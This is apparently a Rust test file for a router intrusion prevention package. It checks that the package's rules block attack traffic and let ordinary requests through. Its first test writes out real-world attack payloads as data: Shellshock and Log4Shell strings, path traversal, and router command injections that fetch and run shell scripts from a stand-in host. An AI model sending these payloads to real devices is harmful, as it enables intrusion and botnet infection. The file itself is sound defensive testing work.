//! The rules that the package installs: all of them can be used, find attacks written for this test, and leave
//! ordinary requests alone.
use karamazov_ips::engine::{Engine, Settings, Verdict};
use karamazov_ips::packet::{ACK, SYN};
use karamazov_ips::rules::{Loaded, Net};

const RULES: &str = include_str!("../../../../openwrt/karamazov-ips/files/ips.rules");
const OUTSIDE: [u8; 4] = [203, 0, 113, 5];
const INSIDE: [u8; 4] = [192, 168, 1, 10];

fn engine() -> Engine {
    let mut loaded = Loaded::default();
    loaded.add(RULES, 1000);
    assert!(loaded.left_out.is_empty(), "{:?}", loaded.left_out);
    assert!(loaded.rules.len() > 100);
    let settings = Settings {
        prevent: true,
        home: vec![Net::parse("192.168.0.0/16").unwrap()],
        max_flows: 4096,
        max_held: 4 << 20,
        spared: Vec::new(),
    };
    Engine::new(loaded.rules, settings)
}

fn packet(proto: u8, from: ([u8; 4], u16), to: ([u8; 4], u16), rest: &[u8], data: &[u8]) -> Vec<u8> {
    let size = (20 + 4 + rest.len() + data.len()) as u16;
    let mut p = vec![0x45, 0];
    p.extend(size.to_be_bytes());
    p.extend([0, 0, 0, 0, 64, proto, 0, 0]);
    p.extend(from.0);
    p.extend(to.0);
    p.extend(from.1.to_be_bytes());
    p.extend(to.1.to_be_bytes());
    p.extend(rest);
    p.extend(data);
    p
}

struct Lab {
    engine: Engine,
    port: u16,
    now: u64,
}

impl Lab {
    /// One connection in pieces of 1000 bytes. Says whether it was cut, and how many alerts there were.
    fn tcp(&mut self, client: [u8; 4], server: ([u8; 4], u16), data: &[u8]) -> (bool, usize) {
        self.port += 1;
        let client = (client, self.port);
        let head = |seq: u32, ack: u32, flags: u8| {
            let mut h = seq.to_be_bytes().to_vec();
            h.extend(ack.to_be_bytes());
            h.extend([0x50, flags, 4, 0, 0, 0, 0, 0]);
            h
        };
        let mut alerts = Vec::new();
        self.now += 100;
        let answer = packet(6, server, client, &head(5000, 1001, SYN | ACK), b"");
        self.engine.packet(&answer, true, self.now, &mut alerts);
        let mut cut = false;
        for (i, piece) in data.chunks(1000).enumerate() {
            let p = packet(6, client, server, &head(1001 + 1000 * i as u32, 5001, ACK), piece);
            cut |= self.engine.packet(&p, false, self.now, &mut alerts) != Verdict::Pass;
        }
        (cut, alerts.len())
    }

    fn udp(&mut self, port: u16, data: &[u8]) -> bool {
        self.port += 1;
        let size = (8 + data.len()) as u16;
        let mut rest = size.to_be_bytes().to_vec();
        rest.extend([0, 0]);
        let p = packet(17, (OUTSIDE, self.port), (INSIDE, port), &rest, data);
        self.engine.packet(&p, false, self.now, &mut Vec::new()) != Verdict::Pass
    }
}

fn lab() -> Lab {
    Lab {
        engine: engine(),
        port: 20_000,
        now: 1,
    }
}

fn get(address: &str, header: &str) -> Vec<u8> {
    format!("GET {address} HTTP/1.1\r\nHost: device.example\r\n{header}\r\n").into_bytes()
}

fn post(address: &str, kind: &str, body: &str) -> Vec<u8> {
    let size = body.len();
    format!("POST {address} HTTP/1.1\r\nHost: device.example\r\nContent-Type: {kind}\r\nContent-Length: {size}\r\n\r\n{body}")
        .into_bytes()
}

const FORM: &str = "application/x-www-form-urlencoded";

#[test]
fn attacks_are_cut_off() {
    let web = [
        get("/cgi-bin/;cd+/tmp;wget+http://198.51.100.9/a.sh;sh+a.sh", ""),
        get(
            "/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.9/jaws;sh+/tmp/jaws",
            "",
        ),
        get("/", "User-Agent: () { :; }; /bin/bash -c 'id'\r\n"),
        get("/", "User-Agent: ${jndi:ldap://198.51.100.9/a}\r\n"),
        get("/", "X-Api-Version: ${${lower:j}ndi:ldap://198.51.100.9/a}\r\n"),
        get("/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", ""),
        get("/vpn/../vpns/cfg/smb.conf", ""),
        post(
            "/GponForm/diag_Form?images/",
            FORM,
            "XWebPageName=diag&dest_host=`busybox+wget+http://198.51.100.9/g`&ipv=0",
        ),
        post(
            "/boaform/admin/formPing",
            FORM,
            "target_addr=%3bwget+http%3a%2f%2f198.51.100.9%2fb+-O+-%7csh&waninf=1",
        ),
        post(
            "/set.cgi",
            "application/json",
            r#"{"ntp":"a;wget http://198.51.100.9/x -O /tmp/x;sh /tmp/x"}"#,
        ),
    ];
    let mut lab = lab();
    for request in &web {
        let text = String::from_utf8_lossy(request);
        assert!(lab.tcp(OUTSIDE, (INSIDE, 80), request).0, "not found: {text}");
    }
    assert!(lab.udp(53413, b"AAAAAAAAnetcore\0"));
    assert!(lab.udp(9999, b"\x0c\x15\x33\x00aaaa"));
    assert!(lab.tcp(OUTSIDE, (INSIDE, 6667), b"AB;id\n").0);
    assert!(
        lab.tcp(OUTSIDE, (INSIDE, 8021), b"auth ClueCon\n\napi system id\n\n")
            .0
    );
}

#[test]
fn ordinary_requests_pass_without_an_alert() {
    let long_text =
        "How to install it: open a terminal, run wget https://example.org/tool.tar.gz; then tar xf \
                     tool.tar.gz && ./configure | tee log. ";
    let web = [
        get("/", ""),
        get("/search?q=how+to+use+wget+and+curl%3B+examples&lang=en", ""),
        get("/a;jsessionid=1A2B?next=/b&x=1", "Cookie: a=1; b=2; c={x}\r\n"),
        get("/cgi-bin/luci/admin/status?_=17", "User-Agent: Wget/1.21\r\n"),
        get("/files/../index.html", ""),
        post("/login.cgi", FORM, "user=admin&password=a%3Bb%7Cc%26d%60e&go=1"),
        post(
            "/comment",
            FORM,
            &format!(
                "title=Notes&text={}",
                long_text.replace(' ', "+").replace('&', "%26")
            ),
        ),
        post(
            "/comment",
            "application/json",
            &format!("{{\"text\":\"{long_text}\"}}"),
        ),
        post("/boaform/admin/formPing", FORM, "target_addr=192.0.2.1&waninf=1"),
        post(
            "/HNAP1/",
            "text/xml",
            "<soap:Envelope><GetDeviceSettings/></soap:Envelope>",
        ),
        post("/upload", "application/octet-stream", &"abc;|`$(".repeat(4000)),
    ];
    let mut lab = lab();
    for request in &web {
        let text = String::from_utf8_lossy(&request[..request.len().min(300)]).into_owned();
        assert_eq!(
            lab.tcp(OUTSIDE, (INSIDE, 80), request),
            (false, 0),
            "from outside: {text}"
        );
        assert_eq!(
            lab.tcp(INSIDE, (OUTSIDE, 80), request),
            (false, 0),
            "from inside: {text}"
        );
    }
    assert!(!lab.udp(
        53,
        b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03org\x00\x00\x01\x00\x01"
    ));
    assert!(!lab.udp(4500, &[0u8; 120]));
    assert_eq!(
        lab.tcp(INSIDE, (OUTSIDE, 6667), b"NICK a\r\nUSER a 0 * :A\r\n"),
        (false, 0)
    );
}
